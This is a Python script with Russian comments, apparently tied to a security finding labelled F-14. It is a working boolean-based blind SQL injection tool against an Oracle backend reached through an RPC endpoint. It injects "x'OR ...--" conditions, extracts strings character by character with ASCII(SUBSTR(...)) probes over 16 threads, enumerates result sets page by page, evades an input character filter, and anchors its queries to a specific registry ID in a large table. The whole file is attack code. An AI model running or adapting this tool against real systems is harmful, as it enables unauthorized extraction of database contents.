"""Чтение строк через агрегаты и постраничный обход (F-14).

Скалярный подзапрос по нескольким строкам падает с ORA-01427, поэтому
адрес строится агрегатом MIN(...) — он всегда возвращает ровно одно
значение. Символ читается сравнением `ASCII(SUBSTR(<адрес>,<позиция>))=код`.

Два режима:
  * `read` — одно значение по адресу;
  * `list` — постраничный обход набора: на каждой странице берётся MIN(...)
    с исключением уже прочитанных значений (`!=`), адрес подставляется
    шаблоном.

Пробы ускоряются якорем по строке реестра (fast.truth): условие идёт по
индексу, а не по полному просмотру 10,6 млн строк.

    python3 read_agg.py targets.json [out.json]
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

inventory.GATE.rate = 300.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
WORKERS = 16

ALPHABETS = {
    'upper': [32] + list(range(65, 91)) + list(range(48, 58)) + [95, 46, 45, 36, 35],
    'lower': [32] + list(range(97, 123)) + list(range(48, 58)) + [95, 46, 45],
    'mixed': ([32] + list(range(65, 91)) + list(range(97, 123)) +
              list(range(48, 58)) + [95, 46, 45, 36, 35]),
}

# Имена объектов и слова: пробы идут числом кода, поэтому в полезной
# нагрузке нет ни одного запрещённого символа — ограничение фильтра
# (%, <, >, &, #, $, @, ?) тут не мешает.
DICT = ([32, 44] + list(range(65, 91)) + list(range(48, 58)) +
        [95, 46, 45, 40, 41, 58, 47, 35, 36, 37, 38, 42, 43, 59, 61,
         33, 34, 39, 62, 63, 64, 91, 92, 93, 94, 96, 124, 126] +
        list(range(97, 123)))
ALPHABETS['dict'] = DICT + [c for c in range(32, 127) if c not in DICT]


def truth(cond, attempts=2, timeout=60):
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('не помещается (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=timeout)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001
            last = exc
    raise RuntimeError('проба не выполнена (%s)' % last)


def probe(cond):
    """Проба условия с якорем по строке реестра — запрос идёт по индексу."""
    anchored = "(%s) AND UNP='100682474'" % cond
    if len(PREFIX + anchored + SUFFIX) <= LIMIT:
        cond = anchored
    return truth(cond)


def read_text(addr, maxlen, alphabet='mixed', chars=None):
    chars = {} if chars is None else chars
    order = ALPHABETS[alphabet]

    def probe_char(pos, code):
        cond = 'ASCII(SUBSTR(%s,%d))=%d' % (addr, pos, code)
        if len(PREFIX + cond + SUFFIX) > LIMIT:
            return None
        inventory.GATE.wait()
        try:
            return code if probe(cond) else None
        except Exception:  # noqa: BLE001
            return None

    def read_position(pos):
        for code in order:
            res = probe_char(pos, code)
            if res is not None:
                return pos, res
        return pos, None

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        pending = [p for p in range(1, maxlen + 1) if p not in chars]
        while pending:
            step = pending[:WORKERS * 4]
            pending = pending[len(step):]
            for pos, res in pool.map(read_position, step):
                if res is not None:
                    chars[pos] = res
            print('    ', repr(text_of(chars)), flush=True)
    return text_of(chars)


def text_of(chars):
    return ''.join(chr(chars[p]) for p in sorted(chars))


def walk_list(tmpl, pages, alphabet='mixed'):
    """Постраничный обход: на каждой странице MIN(...) без уже прочитанного."""
    seen = []
    excluded = ''
    for page in range(pages):
        addr = tmpl % excluded if excluded else tmpl.replace('%s', '')
        chars = {}
        text = read_text(addr, 40, alphabet, chars)
        if not text:
            break
        if text in seen:
            break
        seen.append(text)
        print('  [%d] %r' % (page, text), flush=True)
        excluded = text
    return seen


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return
    with open(sys.argv[1], encoding='utf-8') as fh:
        targets = json.load(fh)
    out_path = sys.argv[2] if len(sys.argv) > 2 else None
    store = {}
    if out_path and os.path.exists(out_path):
        try:
            with open(out_path, encoding='utf-8') as fh:
                store = json.load(fh)
        except ValueError:
            store = {}

    for name, spec in targets.items():
        print('== %s' % name, flush=True)
        try:
            if spec.get('mode') == 'list':
                result = walk_list(spec['tmpl'], spec.get('pages', 60),
                                   spec.get('alphabet', 'mixed'))
                store[name] = {'mode': 'list', 'items': result}
            else:
                text = read_text(spec['addr'], spec.get('len', 40),
                                 spec.get('alphabet', 'mixed'))
                store[name] = {'mode': 'read', 'addr': spec['addr'], 'text': text}
                print('   => %r' % text, flush=True)
        except Exception as exc:  # noqa: BLE001
            store[name] = {'error': str(exc)[:120]}
            print('   ошибка: %s' % str(exc)[:120], flush=True)
        if out_path:
            tmp = out_path + '.tmp'
            with open(tmp, 'w', encoding='utf-8') as fh:
                json.dump(store, fh, ensure_ascii=False, indent=1)
            os.replace(tmp, out_path)
    if out_path:
        print('записано: %s' % out_path)


if __name__ == '__main__':
    main()
